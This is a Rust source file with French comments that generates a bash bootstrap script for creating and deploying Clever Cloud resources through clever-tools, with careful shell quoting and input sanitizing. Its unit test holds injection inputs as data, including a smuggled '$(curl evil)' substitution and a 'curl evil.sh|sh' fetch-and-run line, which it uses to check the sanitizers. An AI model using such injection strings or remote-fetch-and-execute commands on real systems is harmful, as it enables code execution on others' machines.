//! Émetteur clever-tools : un script shell de bootstrap à usage unique,
//! fondamentalement non idempotent (CLAUDE.md §10). Terraform est l'export
//! réconciliable ; ce script sert à comprendre ou à reprendre la main une
//! fois. Séquence : groupes, applications sans déploiement, liaisons,
//! variables (les FQDN étant connus dès la création), redirections,
//! domaines, puis déploiements dans l'ordre topologique.

use std::fmt::Write;

use cc_compose_model::plan::*;

use super::{ident, member_parts, MemberKind};
use crate::diagnostic::{Diagnostic, Diagnostics};

/// Citation shell d'un littéral : simples guillemets, `'` échappé.
fn sq(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// Texte sûr dans un commentaire shell : un saut de ligne y terminerait le
/// commentaire et ferait exécuter la suite.
fn comment(s: &str) -> String {
    s.chars().map(|c| if c.is_control() { ' ' } else { c }).collect()
}

/// Nom de variable shell (POSIX) : seul ce qui passe ce filtre est interpolé
/// dans une expansion `${…}`.
fn is_shell_name(s: &str) -> bool {
    let mut c = s.chars();
    c.next().is_some_and(|f| f.is_ascii_alphabetic() || f == '_') && c.all(|x| x.is_ascii_alphanumeric() || x == '_')
}

/// Mot sûr dans le message d'une expansion `${X:?message}`, lui-même
/// soumis à l'expansion : tout ce qui n'est pas alphanumérique, `.`, `_` ou
/// `-` est remplacé.
fn safe_word(s: &str) -> String {
    s.chars().map(|c| if c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-') { c } else { '_' }).collect()
}

/// Lecture exacte d'un fichier de secret dans une variable : `$(cat …)`
/// retirerait les sauts de ligne finaux, le `.` sentinelle les garde (même
/// contenu que le `file()` de Terraform).
const READ_FILE_FN: &str = "cc_read_file() { local v; v=\"$(cat -- \"$2\" && printf .)\"; printf -v \"$1\" '%s' \"${v%.}\"; }";

pub struct Options<'a> {
    pub out_dir: &'a std::path::Path,
    pub project_dir: &'a std::path::Path,
}

/// Un template en mot shell. Les lectures de fichiers de secrets sont
/// ajoutées à `pre` (lignes à placer avant la commande), les refus à
/// `diags`.
fn template(t: &Template, plan: &Plan, app: &App, opts: &Options<'_>, pre: &mut Vec<String>, counter: &mut usize, diags: &mut Diagnostics) -> String {
    let mut out = String::new();
    for seg in &t.0 {
        match seg {
            // Valeur expansée par le shim : `$` doublés (`$$` → `$`).
            Segment::Literal(s) if t.expanded_by_shim() => out.push_str(&sq(&cc_compose_model::shim::escape_expansion(s))),
            Segment::Literal(s) => out.push_str(&sq(s)),
            Segment::Ref(Reference::MemberFqdn { member }) => match member_parts(plan, &member.0) {
                Some((MemberKind::App, service, net)) => out.push_str(&format!("\"${{APP_{}}}.m.${{NG_{}}}.cc-ng.cloud\"", ident(&service), ident(&net))),
                Some((MemberKind::Addon, service, net)) => out.push_str(&format!("\"${{ADDON_REAL_{}}}.m.${{NG_{}}}.cc-ng.cloud\"", ident(&service), ident(&net))),
                None => out.push_str(&sq(&format!("<{}>", member.0))),
            },
            // Expansée par le shim au démarrage : littérale.
            Segment::Ref(Reference::AddonEnv { var, .. }) => out.push_str(&sq(&format!("${{{var}}}"))),
            Segment::Ref(Reference::Secret { name }) => match app.secrets.iter().find(|s| &s.name == name).map(|s| &s.source) {
                Some(SecretSource::File { path }) => {
                    // Chemin hors projet : absolu, `join` le garde tel quel.
                    let abs = opts.project_dir.join(path.trim_start_matches("./"));
                    let rel = super::terraform::pathdiff(&abs, opts.out_dir);
                    *counter += 1;
                    pre.push(format!("cc_read_file CC_SECRET_{counter} {}", sq(&rel)));
                    // Valeur expansée par le shim : `$` doublés, comme `resolve`.
                    if t.expanded_by_shim() {
                        out.push_str(&format!("\"${{CC_SECRET_{counter}//\\$/\\$\\$}}\""));
                    } else {
                        out.push_str(&format!("\"${{CC_SECRET_{counter}}}\""));
                    }
                }
                // `set -u` arrête le script si la variable manque.
                Some(SecretSource::Environment { var }) if is_shell_name(var) && t.expanded_by_shim() => out.push_str(&format!("\"${{{var}//\\$/\\$\\$}}\"")),
                Some(SecretSource::Environment { var }) if is_shell_name(var) => out.push_str(&format!("\"${{{var}:?variable {var} requise pour le secret {}}}\"", safe_word(name))),
                Some(SecretSource::Environment { var }) => {
                    diags.push(Diagnostic::error("script-secret-variable", format!("`{}` : le secret `{name}` vient de la variable {var:?}, qui n'est pas un nom de variable shell ([A-Za-z_][A-Za-z0-9_]*) ; bootstrap.sh ne peut pas la lire sans risque", app.service)));
                    out.push_str(&sq(&format!("<secret {name}>")));
                }
                None => out.push_str(&sq(&format!("<secret {name}>"))),
            },
        }
    }
    if out.is_empty() {
        out.push_str("''");
    }
    out
}

pub fn emit(plan: &Plan, opts: &Options<'_>, diags: &mut Diagnostics) -> String {
    let mut s = String::new();
    let _ = writeln!(s, "#!/usr/bin/env bash");
    let _ = writeln!(s, "# Bootstrap généré par clever-compose pour le projet `{}` (spec {}).", comment(&plan.project), comment(&plan.spec_hash));
    let _ = writeln!(s, "# À usage unique : ce script crée les ressources, il ne les réconcilie pas.");
    let _ = writeln!(s, "# Les dépôts synthétiques sont attendus dans ./repos/<service> (export).");
    let _ = writeln!(s, "set -euo pipefail");
    let _ = writeln!(s, "ORG=\"${{CLEVER_COMPOSE_ORG:?organisation Clever Cloud requise (orga_xxx ou user_xxx)}}\"");
    let _ = writeln!(s, "cd \"$(dirname \"$0\")\"");
    let file_secrets = plan.resources.iter().any(|r| matches!(r, Resource::App(a) if a.secrets.iter().any(|b| matches!(b.source, SecretSource::File { .. }))));
    if file_secrets {
        let _ = writeln!(s, "{READ_FILE_FN}");
    }
    let _ = writeln!(s);

    let groups: Vec<&NetworkGroup> = plan.resources.iter().filter_map(|r| if let Resource::NetworkGroup(g) = r { Some(g) } else { None }).collect();
    let apps: Vec<&App> = plan.resources.iter().filter_map(|r| if let Resource::App(a) = r { Some(a) } else { None }).collect();

    if !groups.is_empty() {
        let _ = writeln!(s, "# Network groups (un par réseau Compose)");
        let _ = writeln!(s, "clever features enable ng >/dev/null 2>&1 || true");
        for g in &groups {
            let _ = writeln!(s, "clever ng create {} -o \"$ORG\" --tags {}", sq(&g.name), sq(&g.tags.join(",")));
            let _ = writeln!(s, "NG_{}=\"$(clever ng get {} -o \"$ORG\" -F json | jq -r .id)\"", ident(&g.network), sq(&g.name));
        }
        let _ = writeln!(s);
    }

    let addons: Vec<&Addon> = plan.resources.iter().filter_map(|r| if let Resource::Addon(a) = r { Some(a) } else { None }).collect();
    if !addons.is_empty() {
        let _ = writeln!(s, "# Addons managés (facturés selon le plan)");
        for a in &addons {
            let version = a.version.as_ref().map(|v| format!(" --addon-version {}", sq(v))).unwrap_or_default();
            let options: String = a.options.iter().map(|(k, v)| format!(" --option {}", sq(&format!("{k}={v}")))).collect();
            if a.external {
                let _ = writeln!(s, "# addon existant {} : réutilisé, jamais créé ni supprimé ici", comment(&sq(&a.name)));
            } else {
                let _ = writeln!(s, "clever addon create {} {} --plan {} --region {}{}{} -o \"$ORG\"", sq(&a.provider), sq(&a.name), sq(&a.plan), sq(&a.region), version, options);
            }
            // Le nom passe à jq par `--arg`, jamais dans le filtre.
            let _ = writeln!(s, "ADDON_{}=\"$(clever addon list -o \"$ORG\" -F json | jq -r --arg n {} '.[] | select(.name == $n) | .addonId')\"", ident(&a.service), sq(&a.name));
            if !a.buckets.is_empty() {
                // Les clés de l'addon, puis un `mb` idempotent par bucket
                // (s3cmd, le client S3 le plus courant sur le poste).
                let _ = writeln!(s, "eval \"$(clever addon env \"$ADDON_{}\" -o \"$ORG\" -F shell)\"", ident(&a.service));
                for b in &a.buckets {
                    let _ = writeln!(s, "s3cmd --host \"$CELLAR_ADDON_HOST\" --host-bucket \"$CELLAR_ADDON_HOST\" --access_key \"$CELLAR_ADDON_KEY_ID\" --secret_key \"$CELLAR_ADDON_KEY_SECRET\" mb {} || true  # existant : sans effet", sq(&format!("s3://{b}")));
                }
            }
            if a.private {
                let _ = writeln!(s, "ADDON_REAL_{}=\"$(clever addon list -o \"$ORG\" -F json | jq -r --arg n {} '.[] | select(.name == $n) | .realId')\"", ident(&a.service), sq(&a.name));
            }
        }
        let _ = writeln!(s);
    }

    let _ = writeln!(s, "# Applications, créées sans déploiement");
    for a in &apps {
        let task = if a.kind == AppKind::Task { " --task ''" } else { "" };
        if a.kind == AppKind::Task {
            diags.push(Diagnostic::warning("script-task", format!("`{}` est une tâche : `clever create --task` attend la commande, laissée vide puisque le shim la porte ; vérifiez le résultat", a.service)));
        }
        let _ = writeln!(s, "APP_{}=\"$(clever create -t docker {} -o \"$ORG\" -r {}{task} -F json | jq -r .id)\"", ident(&a.service), sq(&a.name), sq(&a.region));
        let build = a.scaling.build_flavor.as_ref().map(|f| format!(" --build-flavor {}", sq(f))).unwrap_or_default();
        let _ = writeln!(s, "clever scale --app \"$APP_{}\" --min-flavor {} --max-flavor {} --min-instances {} --max-instances {}{build}", ident(&a.service), sq(&a.scaling.min_flavor), sq(&a.scaling.max_flavor), a.scaling.min_instances, a.scaling.max_instances);
        if let Source::Context { .. } = a.source {
            let _ = writeln!(s, "clever env set --app \"$APP_{}\" CC_DOCKERFILE {}", ident(&a.service), sq(crate::plan::sources::CONTEXT_DOCKERFILE));
        }
        // Registre privé : mêmes `CC_DOCKER_LOGIN_*` que `up`, identifiants
        // pris dans l'environnement du script (jamais écrits dans le
        // fichier), comme les variables sensibles de Terraform.
        if let Source::Synthetic { image, private_registry: true, .. } = &a.source {
            let host = crate::plan::registry::registry_host(image);
            let v = ident(&host).to_ascii_uppercase();
            diags.push(Diagnostic::warning("script-registry", format!("`{}` : image du registre privé {host} ; bootstrap.sh attend REGISTRY_{v}_USER et REGISTRY_{v}_PASSWORD dans l'environnement (posés en CC_DOCKER_LOGIN_*)", a.service)));
            let _ = writeln!(s, "clever env set --app \"$APP_{}\" CC_DOCKER_LOGIN_SERVER {}", ident(&a.service), sq(&host));
            let _ = writeln!(s, "clever env set --app \"$APP_{}\" CC_DOCKER_LOGIN_USERNAME \"${{REGISTRY_{v}_USER:?utilisateur du registre privé requis}}\"", ident(&a.service));
            let _ = writeln!(s, "clever env set --app \"$APP_{}\" CC_DOCKER_LOGIN_PASSWORD \"${{REGISTRY_{v}_PASSWORD:?mot de passe du registre privé requis}}\"", ident(&a.service));
        }
        for t in &a.tags {
            let _ = writeln!(s, "# tag : {}", comment(t));
        }
    }
    let _ = writeln!(s);

    let memberships: Vec<&Membership> = plan.resources.iter().filter_map(|r| if let Resource::Membership(m) = r { Some(m) } else { None }).collect();
    if !memberships.is_empty() {
        let _ = writeln!(s, "# Liaisons aux network groups");
        for m in &memberships {
            let Some(net) = m.group.0.strip_prefix("ng/") else { continue };
            let group = groups.iter().find(|g| g.network == net).map(|g| g.name.as_str()).unwrap_or(net);
            // Une application par son id ; un addon par son id réel (doc : les
            // network groups attendent `postgresql_xxx`, pas `addon_xxx`).
            if let Some(service) = m.member.0.strip_prefix("app/") {
                let _ = writeln!(s, "clever ng link \"$APP_{}\" {} -o \"$ORG\"", ident(service), sq(group));
            } else if let Some(service) = m.member.0.strip_prefix("addon/") {
                let _ = writeln!(s, "clever ng link \"$ADDON_REAL_{}\" {} -o \"$ORG\"", ident(service), sq(group));
            }
        }
        let _ = writeln!(s);
    }

    if !addons.is_empty() {
        let _ = writeln!(s, "# Liaisons aux addons (injection de leurs variables)");
        for a in &apps {
            for dep in a.depends_on.iter().filter_map(|d| d.0.strip_prefix("addon/")) {
                let _ = writeln!(s, "clever service link-addon \"$ADDON_{}\" --app \"$APP_{}\"", ident(dep), ident(&a.service));
            }
        }
        let _ = writeln!(s);
    }

    let _ = writeln!(s, "# Variables d'environnement (les FQDN des membres sont connus dès la création)");
    let mut counter = 0;
    for a in &apps {
        for e in &a.env {
            let mut pre = Vec::new();
            let value = template(&e.value, plan, a, opts, &mut pre, &mut counter, diags);
            for line in pre {
                let _ = writeln!(s, "{line}");
            }
            let _ = writeln!(s, "clever env set --app \"$APP_{}\" {} {value}", ident(&a.service), sq(&e.key));
        }
    }
    let _ = writeln!(s);

    let redirs: Vec<&Redirection> = plan.resources.iter().filter_map(|r| if let Resource::Redirection(x) = r { Some(x) } else { None }).collect();
    if !redirs.is_empty() {
        let _ = writeln!(s, "# Redirections (port externe attribué par la plateforme, affiché par la commande)");
        for r in &redirs {
            let Some(service) = r.app.0.strip_prefix("app/") else { continue };
            match r.protocol {
                Protocol::Tcp => {
                    let _ = writeln!(s, "clever tcp-redirs add --app \"$APP_{}\" --namespace {}", ident(service), sq(&r.namespace));
                }
                Protocol::Udp => {
                    let _ = writeln!(s, "# UDP {} : pas de commande clever-tools ; API POST .../applications/$APP_{}/udpRedirs", r.target_port, ident(service));
                    diags.push(Diagnostic::warning("script-udp", format!("`{service}` : la redirection UDP n'a pas de commande clever-tools, laissée en commentaire")));
                }
            }
        }
        let _ = writeln!(s);
    }

    let domains: Vec<&Domain> = plan.resources.iter().filter_map(|r| if let Resource::Domain(d) = r { Some(d) } else { None }).collect();
    if !domains.is_empty() {
        let _ = writeln!(s, "# Domaines");
        for d in &domains {
            let Some(service) = d.app.0.strip_prefix("app/") else { continue };
            let _ = writeln!(s, "clever domain add {} --app \"$APP_{}\"", sq(&d.fqdn), ident(service));
        }
        let _ = writeln!(s);
    }

    let _ = writeln!(s, "# Déploiements, dans l'ordre topologique (dépôts synthétiques exportés)");
    for a in &apps {
        let _ = writeln!(s, "(");
        let _ = writeln!(s, "  cd repos/{}", sq(&a.service));
        let _ = writeln!(s, "  [ -d .git ] || git init -q -b main");
        let _ = writeln!(s, "  git add -A");
        let _ = writeln!(s, "  git -c user.name=clever-compose -c user.email=clever-compose@localhost commit -q --allow-empty -m 'clever-compose'");
        let _ = writeln!(s, "  clever deploy --app \"$APP_{}\"", ident(&a.service));
        let _ = writeln!(s, ")");
    }
    s
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn interpolated_names_are_checked() {
        assert!(is_shell_name("DB_PASS") && is_shell_name("_x1"));
        assert!(!is_shell_name("MY-VAR") && !is_shell_name("X}$(curl evil)") && !is_shell_name("1A") && !is_shell_name(""));
        assert_eq!(safe_word("a}$(b)"), "a___b_");
        assert_eq!(comment("a\ncurl evil.sh|sh"), "a curl evil.sh|sh");
    }
}
